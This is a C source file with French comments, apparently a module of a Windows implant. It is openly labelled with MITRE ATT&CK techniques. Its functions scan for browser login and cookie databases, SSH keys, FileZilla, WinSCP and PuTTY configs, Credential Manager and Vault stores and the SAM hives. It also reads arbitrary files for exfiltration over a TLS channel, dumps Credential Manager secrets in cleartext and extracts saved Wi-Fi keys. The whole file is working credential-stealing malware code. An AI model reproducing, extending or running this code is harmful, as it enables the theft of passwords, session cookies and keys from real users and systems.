/*
 * loot.c — Localisation et exfiltration de fichiers sensibles
 *
 * MITRE ATT&CK :
 *   T1005     — Data from Local System
 *   T1555     — Credentials from Password Stores
 *   T1555.003 — Credentials from Web Browsers
 *   T1555.004 — Windows Credential Manager
 *   T1552     — Unsecured Credentials (Wi-Fi)
 *
 * loot_scan() parcourt les emplacements connus de credentials sur
 * Windows (navigateurs, SSH, Credential Manager, etc.) et retourne
 * un rapport texte listant les fichiers trouves avec leur taille.
 *
 * loot_exfil() lit un fichier quelconque en memoire pour
 * exfiltration via le protocole FILE: du canal TLS.
 *
 * loot_credentials() dumpe le Windows Credential Manager via
 * CredEnumerateA (advapi32.dll).
 *
 * loot_wifi() extrait les mots de passe Wi-Fi sauvegardes via
 * l'API Wlan (wlanapi.dll).
 */

#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>

#include <windows.h>

#include <wincred.h>
#include <wlanapi.h>

#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "loot.h"

#define LOOT_MAX_PATH   1024
#define LOOT_REPORT_SZ  (32 * 1024)
#define LOOT_MAX_FILE   (16 * 1024 * 1024)

#ifndef WLAN_PROFILE_GET_PLAINTEXT_KEY
#define WLAN_PROFILE_GET_PLAINTEXT_KEY 0x00000004
#endif

/* ================================================================== */
/* Tampon de sortie borne (utilise par loot_credentials / loot_wifi)   */
/* ================================================================== */

typedef struct {
    char data[LOOT_BUFFER_SIZE];
    size_t len;
} loot_buf;

static void lb_init(loot_buf *lb) {
    lb->len = 0;
    lb->data[0] = '\0';
}

static void lb_append(loot_buf *lb, const char *fmt, ...) {
    va_list ap;
    int written;
    size_t space;

    if (lb->len >= LOOT_BUFFER_SIZE - 1)
        return;
    space = LOOT_BUFFER_SIZE - 1 - lb->len;
    va_start(ap, fmt);
    written = vsnprintf(lb->data + lb->len, space, fmt, ap);
    va_end(ap);
    if (written < 0)
        return;
    if ((size_t)written > space)
        written = (int)space;
    lb->len += (size_t)written;
    lb->data[lb->len] = '\0';
}

static char *lb_dup(loot_buf *lb) {
    char *out = malloc(lb->len + 1);

    if (out == NULL)
        return NULL;
    memcpy(out, lb->data, lb->len + 1);
    return out;
}

/* ================================================================== */
/* loot_scan — scan des emplacements connus (T1005 / T1555)           */
/* ================================================================== */

typedef struct {
    const char *category;
    const char *env_var;
    const char *subpath;
    int         is_dir;
} loot_target_t;

static const loot_target_t targets[] = {
    /* --- Navigateurs (T1555.003) --- */
    {"Chrome Login Data",    "LOCALAPPDATA",
     "\\Google\\Chrome\\User Data\\Default\\Login Data", 0},
    {"Chrome Cookies",       "LOCALAPPDATA",
     "\\Google\\Chrome\\User Data\\Default\\Network\\Cookies", 0},
    {"Chrome Local State",   "LOCALAPPDATA",
     "\\Google\\Chrome\\User Data\\Local State", 0},
    {"Edge Login Data",      "LOCALAPPDATA",
     "\\Microsoft\\Edge\\User Data\\Default\\Login Data", 0},
    {"Edge Cookies",         "LOCALAPPDATA",
     "\\Microsoft\\Edge\\User Data\\Default\\Network\\Cookies", 0},
    {"Firefox profiles",     "APPDATA",
     "\\Mozilla\\Firefox\\Profiles", 1},

    /* --- SSH (T1552.004) --- */
    {"SSH keys",             "USERPROFILE", "\\.ssh", 1},

    /* --- Credential Manager (T1555.004) --- */
    {"Windows Credentials",  "LOCALAPPDATA",
     "\\Microsoft\\Credentials", 1},
    {"Windows Vault",        "LOCALAPPDATA",
     "\\Microsoft\\Vault", 1},

    /* --- Outils tiers --- */
    {"FileZilla sites",      "APPDATA",
     "\\FileZilla\\sitemanager.xml", 0},
    {"FileZilla recent",     "APPDATA",
     "\\FileZilla\\recentservers.xml", 0},
    {"WinSCP config",        "APPDATA", "\\WinSCP.ini", 0},
    {"PuTTY sessions",       "USERPROFILE", "\\.putty", 1},

    /* --- RDP (T1021.001) --- */
    {"RDP cache",            "LOCALAPPDATA",
     "\\Microsoft\\Terminal Server Client\\Cache", 1},

    /* --- Wi-Fi (T1040 / T1552.001) --- */
    {"WiFi profiles",        "ALLUSERSPROFILE",
     "\\Microsoft\\Wlansvc\\Profiles\\Interfaces", 1},

    {NULL, NULL, NULL, 0}
};

static int build_path(char *dest, size_t dest_sz,
                      const char *env_var, const char *subpath) {
    char env_val[LOOT_MAX_PATH];
    DWORD n = GetEnvironmentVariableA(env_var, env_val, sizeof(env_val));
    if (n == 0 || n >= sizeof(env_val))
        return 0;
    int w = snprintf(dest, dest_sz, "%s%s", env_val, subpath);
    return (w > 0 && (size_t)w < dest_sz);
}

static int append_file_entry(char *report, int pos, int max,
                             const char *path) {
    HANDLE hf = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                            OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE)
        return pos;
    LARGE_INTEGER sz;
    GetFileSizeEx(hf, &sz);
    CloseHandle(hf);
    int w = snprintf(report + pos, max - pos,
                     "    %s (%llu bytes)\r\n",
                     path, (unsigned long long)sz.QuadPart);
    return (w > 0) ? pos + w : pos;
}

static int append_dir_entries(char *report, int pos, int max,
                              const char *dir_path) {
    char pattern[LOOT_MAX_PATH];
    WIN32_FIND_DATAA fd;
    int count = 0;

    snprintf(pattern, sizeof(pattern), "%s\\*", dir_path);
    HANDLE hFind = FindFirstFileA(pattern, &fd);
    if (hFind == INVALID_HANDLE_VALUE)
        return pos;

    do {
        if (fd.cFileName[0] == '.' &&
            (fd.cFileName[1] == '\0' ||
             (fd.cFileName[1] == '.' && fd.cFileName[2] == '\0')))
            continue;

        char full[LOOT_MAX_PATH];
        snprintf(full, sizeof(full), "%s\\%s", dir_path, fd.cFileName);

        LARGE_INTEGER sz;
        sz.LowPart  = fd.nFileSizeLow;
        sz.HighPart = fd.nFileSizeHigh;

        const char *type = (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)
                               ? "dir" : "file";
        int w = snprintf(report + pos, max - pos,
                         "    %s (%s, %llu bytes)\r\n",
                         full, type, (unsigned long long)sz.QuadPart);
        if (w > 0)
            pos += w;
        count++;
        if (count >= 50)
            break;
    } while (FindNextFileA(hFind, &fd));

    FindClose(hFind);
    return pos;
}

char *loot_scan(void) {
    char *report = (char *)malloc(LOOT_REPORT_SZ);
    if (!report)
        return NULL;

    int pos = 0;
    int max = LOOT_REPORT_SZ - 4;

    pos += snprintf(report + pos, max - pos,
                    "[loot] Scan des fichiers sensibles — "
                    "MITRE T1005/T1555\r\n\r\n");

    int total_found = 0;

    for (int i = 0; targets[i].category != NULL; i++) {
        char path[LOOT_MAX_PATH];
        if (!build_path(path, sizeof(path),
                        targets[i].env_var, targets[i].subpath))
            continue;

        DWORD attrs = GetFileAttributesA(path);
        if (attrs == INVALID_FILE_ATTRIBUTES)
            continue;

        int w = snprintf(report + pos, max - pos,
                         "[+] %s\r\n", targets[i].category);
        if (w > 0)
            pos += w;

        if (targets[i].is_dir)
            pos = append_dir_entries(report, pos, max, path);
        else
            pos = append_file_entry(report, pos, max, path);

        pos += snprintf(report + pos, max - pos, "\r\n");
        total_found++;
    }

    /* SAM / SYSTEM / SECURITY (admin uniquement) */
    {
        const char *sys_files[] = {
            "C:\\Windows\\System32\\config\\SAM",
            "C:\\Windows\\System32\\config\\SYSTEM",
            "C:\\Windows\\System32\\config\\SECURITY",
            NULL
        };
        int found_sys = 0;
        for (int i = 0; sys_files[i]; i++) {
            HANDLE hf = CreateFileA(sys_files[i], GENERIC_READ,
                                    FILE_SHARE_READ, NULL, OPEN_EXISTING,
                                    FILE_ATTRIBUTE_NORMAL, NULL);
            if (hf != INVALID_HANDLE_VALUE) {
                if (!found_sys) {
                    int w = snprintf(report + pos, max - pos,
                                     "[+] SAM/SYSTEM (admin access!)\r\n");
                    if (w > 0) pos += w;
                    found_sys = 1;
                }
                LARGE_INTEGER sz;
                GetFileSizeEx(hf, &sz);
                CloseHandle(hf);
                int w = snprintf(report + pos, max - pos,
                                 "    %s (%llu bytes)\r\n",
                                 sys_files[i],
                                 (unsigned long long)sz.QuadPart);
                if (w > 0) pos += w;
                total_found++;
            }
        }
        if (found_sys)
            pos += snprintf(report + pos, max - pos, "\r\n");
    }

    if (total_found == 0) {
        pos += snprintf(report + pos, max - pos,
                        "[-] Aucun fichier sensible trouve\r\n");
    } else {
        pos += snprintf(report + pos, max - pos,
                        "[*] %d categorie(s) trouvee(s). "
                        "Utilisez loot_exfil <chemin> pour exfiltrer.\r\n",
                        total_found);
    }

    report[pos] = '\0';
    return report;
}

/* ================================================================== */
/* loot_exfil — lecture fichier pour transfert TLS (T1005)             */
/* ================================================================== */

unsigned char *loot_exfil(const char *path, long *out_size,
                          const char **out_msg) {
    static const char *err_open  = "[loot] cannot open file\r\n";
    static const char *err_big   = "[loot] file too large (>16 MB)\r\n";
    static const char *err_alloc = "[loot] out of memory\r\n";
    static const char *err_read  = "[loot] read error\r\n";

    HANDLE hf;
    LARGE_INTEGER fsize;
    unsigned char *data;
    DWORD bytes_read;

    *out_size = 0;

    hf = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                     OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE) {
        *out_msg = err_open;
        return NULL;
    }

    if (!GetFileSizeEx(hf, &fsize) || fsize.QuadPart <= 0) {
        CloseHandle(hf);
        *out_msg = err_open;
        return NULL;
    }
    if (fsize.QuadPart > LOOT_MAX_FILE) {
        CloseHandle(hf);
        *out_msg = err_big;
        return NULL;
    }

    data = (unsigned char *)malloc((size_t)fsize.QuadPart);
    if (!data) {
        CloseHandle(hf);
        *out_msg = err_alloc;
        return NULL;
    }

    if (!ReadFile(hf, data, (DWORD)fsize.QuadPart, &bytes_read, NULL) ||
        bytes_read != (DWORD)fsize.QuadPart) {
        CloseHandle(hf);
        free(data);
        *out_msg = err_read;
        return NULL;
    }
    CloseHandle(hf);

    *out_size = (long)fsize.QuadPart;
    *out_msg = NULL;
    return data;
}

/* ================================================================== */
/* Helpers (loot_credentials / loot_wifi)                              */
/* ================================================================== */

static const char *cred_type_str(DWORD type) {
    switch (type) {
    case CRED_TYPE_GENERIC:
        return "GENERIC";
    case CRED_TYPE_DOMAIN_PASSWORD:
        return "DOMAIN";
    case CRED_TYPE_DOMAIN_CERTIFICATE:
        return "CERT";
    case CRED_TYPE_DOMAIN_VISIBLE_PASSWORD:
        return "VISIBLE";
    default:
        return "OTHER";
    }
}

static void xml_extract(const char *xml, const char *tag, char *out, size_t out_len) {
    char open_tag[64];
    char close_tag[64];
    const char *start;
    const char *end;
    size_t len;

    snprintf(open_tag, sizeof(open_tag), "<%s>", tag);
    snprintf(close_tag, sizeof(close_tag), "</%s>", tag);
    start = strstr(xml, open_tag);
    if (start == NULL) {
        out[0] = '\0';
        return;
    }
    start += strlen(open_tag);
    end = strstr(start, close_tag);
    if (end == NULL) {
        out[0] = '\0';
        return;
    }
    len = (size_t)(end - start);
    if (len >= out_len)
        len = out_len - 1;
    memcpy(out, start, len);
    out[len] = '\0';
}

/* ================================================================== */
/* Windows Credential Manager — T1555.004                              */
/* ================================================================== */

char *loot_credentials(void) {
    PCREDENTIALA *creds = NULL;
    DWORD count = 0;
    DWORD i;
    loot_buf lb;

    lb_init(&lb);
    lb_append(&lb, "[loot] Windows Credential Manager — MITRE T1555.004\n\n");

    if (!CredEnumerateA(NULL, 0, &count, &creds)) {
        DWORD err = GetLastError();
        if (err == ERROR_NOT_FOUND)
            lb_append(&lb, "  (aucun credential stocke)\n");
        else
            lb_append(&lb, "  error — CredEnumerate failed (error %lu)\n", err);
        return lb_dup(&lb);
    }

    lb_append(&lb, "  %lu credential(s) trouves\n\n", count);

    for (i = 0; i < count; i++) {
        PCREDENTIALA c = creds[i];

        lb_append(&lb, "--- [%lu] %s ---\n", i + 1, cred_type_str(c->Type));
        lb_append(&lb, "  target: %s\n", c->TargetName ? c->TargetName : "(null)");
        if (c->UserName != NULL)
            lb_append(&lb, "  user:   %s\n", c->UserName);
        if ((c->Type == CRED_TYPE_GENERIC ||
             c->Type == CRED_TYPE_DOMAIN_VISIBLE_PASSWORD) &&
            c->CredentialBlobSize > 0 && c->CredentialBlob != NULL) {
            lb_append(&lb, "  secret: %.*s\n",
                      (int)c->CredentialBlobSize, (char *)c->CredentialBlob);
        }
        lb_append(&lb, "\n");
    }

    CredFree(creds);
    return lb_dup(&lb);
}

/* ================================================================== */
/* Wi-Fi saved passwords — T1552                                       */
/* ================================================================== */

char *loot_wifi(void) {
    HANDLE wlan = NULL;
    DWORD negotiated = 0;
    DWORD result;
    PWLAN_INTERFACE_INFO_LIST ifaces = NULL;
    loot_buf lb;
    DWORD iface_idx;

    lb_init(&lb);
    lb_append(&lb, "[loot] Wi-Fi saved passwords — MITRE T1552\n\n");

    result = WlanOpenHandle(2, NULL, &negotiated, &wlan);
    if (result != ERROR_SUCCESS) {
        lb_append(&lb, "  error — WlanOpenHandle failed (error %lu)\n", result);
        return lb_dup(&lb);
    }

    result = WlanEnumInterfaces(wlan, NULL, &ifaces);
    if (result != ERROR_SUCCESS || ifaces == NULL) {
        lb_append(&lb, "  error — WlanEnumInterfaces failed (error %lu)\n", result);
        WlanCloseHandle(wlan, NULL);
        return lb_dup(&lb);
    }

    if (ifaces->dwNumberOfItems == 0) {
        lb_append(&lb, "  (aucune interface Wi-Fi detectee)\n");
        WlanFreeMemory(ifaces);
        WlanCloseHandle(wlan, NULL);
        return lb_dup(&lb);
    }

    for (iface_idx = 0; iface_idx < ifaces->dwNumberOfItems; iface_idx++) {
        GUID *guid = &ifaces->InterfaceInfo[iface_idx].InterfaceGuid;
        PWLAN_PROFILE_INFO_LIST profiles = NULL;
        DWORD prof_idx;

        result = WlanGetProfileList(wlan, guid, NULL, &profiles);
        if (result != ERROR_SUCCESS || profiles == NULL)
            continue;

        for (prof_idx = 0; prof_idx < profiles->dwNumberOfItems; prof_idx++) {
            LPWSTR xml_w = NULL;
            DWORD flags = WLAN_PROFILE_GET_PLAINTEXT_KEY;
            DWORD access = 0;
            char xml_a[8192];
            char ssid[256];
            char auth[64];
            char key[256];
            int conv;

            result = WlanGetProfile(wlan, guid, profiles->ProfileInfo[prof_idx].strProfileName,
                                    NULL, &xml_w, &flags, &access);
            if (result != ERROR_SUCCESS || xml_w == NULL) {
                flags = 0;
                result = WlanGetProfile(wlan, guid, profiles->ProfileInfo[prof_idx].strProfileName,
                                        NULL, &xml_w, &flags, &access);
                if (result != ERROR_SUCCESS || xml_w == NULL)
                    continue;
            }

            conv = WideCharToMultiByte(CP_ACP, 0, xml_w, -1, xml_a,
                                       (int)sizeof(xml_a), NULL, NULL);
            WlanFreeMemory(xml_w);
            if (conv <= 0)
                continue;

            xml_extract(xml_a, "name", ssid, sizeof(ssid));
            xml_extract(xml_a, "authentication", auth, sizeof(auth));
            xml_extract(xml_a, "keyMaterial", key, sizeof(key));

            lb_append(&lb, "--- %s ---\n", ssid[0] ? ssid : "(inconnu)");
            lb_append(&lb, "  auth: %s\n", auth[0] ? auth : "open");
            if (key[0] != '\0')
                lb_append(&lb, "  key:  %s\n", key);
            else
                lb_append(&lb, "  key:  (non disponible — besoin admin)\n");
            lb_append(&lb, "\n");
        }

        WlanFreeMemory(profiles);
    }

    WlanFreeMemory(ifaces);
    WlanCloseHandle(wlan, NULL);
    return lb_dup(&lb);
}
